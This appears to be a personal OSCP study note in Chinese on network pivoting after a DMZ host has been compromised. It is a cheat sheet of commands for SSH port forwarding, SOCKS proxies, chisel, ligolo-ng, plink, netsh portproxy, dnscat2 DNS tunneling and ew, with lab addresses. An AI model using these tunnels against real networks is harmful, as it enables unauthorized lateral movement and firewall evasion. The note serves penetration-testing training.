---
title: "隧道代理"
published: 2024-10-11T14:51:00.000+00:00
description: "DMZ第一台主机已经拿下，有第二台主机的ssh账密，一二之间通过ssh隧道通信，访问一的445可以访问到第三台的445端口 命令： ssh -qTfnN -D 7080 kali@VPS地址 DMZ第一台主机已经拿下，有第二台主机的ssh账"
category: "OSCP笔记"
tags: ["隧道", "内网"]
draft: false
lang: zh_CN
---
## Linux
### SSH 

```
-g：开启网关，使同一个局域网内的设备都可以访问。不然只有kali的IP才能访问。 
-N：仅实现端口转发功能，不登录ssh。 
-L：表示local，本地端口转发； 

知道目标主机的ssh账密的情况：

本地端口转发，以下命令的意思为，将主机10.10.10.1的4321端口，映射为127.0.0.1的1234端口，也就是说，访问本地的1234端口，相当于访问10.10.10.1的4321端口 

ssh -g -N -L [1234]:[127.0.0.1]:[4321] [cxk]@[10.10.10.1] -p [22] 

远距离端口转发，（不包括攻击机）适合三台，第二台有ssh密码的情况
ssh -N -L 0.0.0.0:4455:172.16.50.217:445 database_admin@10.4.50.215

远程端口转发，以下命令的意思为，将主机10.10.10.1的4321端口映射为192.168.2.1的1234端口，适用于中间主机的情况，回连kali

ssh -g -N -R [1234]:[192.168.2.1]:[4321] [cxk]@[10.10.10.1] -p [22] 

中间主机+远程端口+本地kali 远距离端口转发
ssh -N -R 127.0.0.1:2345:10.4.50.215:5432 kali@192.168.118.4


SOCKS代理，socks5 无账号密码，连接本地127.0.0.1即可 

ssh -g -N -D [127.0.0.1][1234] [ssh帐号]@[ssh服务IP] -p [ssh服务端口]

ssh -N -D 0.0.0.0:9999 database_admin@10.4.187.215




本机kali开放ssh，需要ssh版本7.6以上：
sudo systemctl restart ssh.service
ssh -N -R 9998 kali@192.168.5.66
socks隧道，kali的9998即代表远程主机的
```


### SSH 本地端口转发：

DMZ第一台主机已经拿下，有第二台主机的ssh账密，一二之间通过ssh隧道通信，访问一的445可以访问到第三台的445端口

命令：

```
ssh -N -L 0.0.0.0:4455:172.16.50.217:445 database_admin@10.4.50.215
```

![](./img-01.webp)


### SSH动态端口转发


ssh -qTfnN -D 7080 kali@VPS地址

DMZ第一台主机已经拿下，有第二台主机的ssh账密，一二之间通过ssh隧道通信，通过一的9999可以访问到第二台主机的任何路由

命令：

```
ssh -N -D 0.0.0.0:9999 database_admin@10.4.50.215
```

![](./img-02.webp)

### SSH 远程端口转发

主要是防火墙规避，主机和攻击机通过ssh外联建立隧道，可以访问到DMZ第二台主机的映射端口

需要kali开启ssh

命令：

```
ssh -N -R 127.0.0.1:2345:10.4.50.215:5432 kali@192.168.118.4
```

![](./img-03.webp)

### SSH远程动态端口转发

上面一种场景的增强版，socks隧道：

需要kali开启ssh

命令：

```
ssh -N -R 9998 kali@192.168.118.4
```
![](./img-04.webp)

### sshuttle 工具

适用于有目标ssh密码的情况，可以在主机上直接添加路由

```
https://github.com/sshuttle/sshuttle

sshuttle -r database_admin@192.168.50.63:2222 10.4.50.0/24 172.16.50.0/24
```



### SOCAT 常用

```
socat TCP-LISTEN:8009,fork,reuseaddr tcp:10.4.187.215:22 & 

socat -ddd TCP-LISTEN:1194,fork TCP:51.79.169.191:1194

socat -ddd UDP-LISTEN:1194,fork TCP:51.79.169.191:1194

```



## chisel 工具 扫描速度很慢，如果是访问端口可以接受

http+ssh嵌套

```
https://github.com/jpillora/chisel

场景一，代理被攻击机的本地127.0.0.1:3306

kali当作服务端：
./chisel server -p 6666 --reverse

被攻击机：
./chisel client -v kali_ip:6666 R:0.0.0.0:8888:127.0.0.1:3306

socsk5
./chisel client -v 192.168.45.198:6666 R:5000:socks


```

## ligolo 工具 当前情况下的最好选择

```
https://github.com/sysdream/ligolo
https://github.com/nicocha30/ligolo-ng

kali配置网卡：
sudo ip tuntap add user kali mode tun ligolo && sudo ip link set ligolo up

服务端：
./proxy -selfcert

客户端：
agent.exe -connect 192.168.45.234:11601 -ignore-cert


服务端收到信息后配置：
session
tunnel_start

添加路由：
sudo ip route add 172.16.30.0/24 dev ligolo

```



## 常见命令：

```
ip rout
```

## WINDOWS

### ssh

```
确认ssh：
where ssh

确认版本， 高于7.6才可以远程动态端口转发
ssh.exe -V

命令是一样的：
ssh -N -R 9998 kali@192.168.118.4
```

### plink

应用场景类似于远程端口转发

```
命令：
C:\Windows\Temp\plink.exe -ssh -l kali -pw <YOUR PASSWORD HERE> -R 127.0.0.1:9833:127.0.0.1:3389 192.168.118.4

如果处于非交互式shell:
cmd.exe /c echo y | .\plink.exe -ssh -l kali -pw <YOUR PASSWORD HERE> -R 127.0.0.1:9833:127.0.0.1:3389 192.168.41.7
```

### Netsh

类似于本地端口转发

```
命令：
netsh interface portproxy add v4tov4 listenport=2222 listenaddress=192.168.50.64 connectport=22 connectaddress=10.4.50.215

防火墙允许相关：
netsh advfirewall firewall add rule name="port_forward_ssh_2222" protocol=TCP dir=in localip=192.168.50.64 localport=2222 action=allow
```

## DNS隧道


```
在DNS服务器上运行：
dnscat2-server feline.corp

在受害者服务器上运行：
./dnscat feline.corp


在服务上开启端口转发：
使用会话
window -i 1
端口转发
listen 0.0.0.0:4646 172.16.223.217:4646


```

## ew

```
https://github.com/idlefire/ew

./ew -s ssocksd -l 8888

端口转发：
./ew -s lcx_slave -d 127.0.0.1 -e 8888 -f 127.0.0.1 -g 9999
```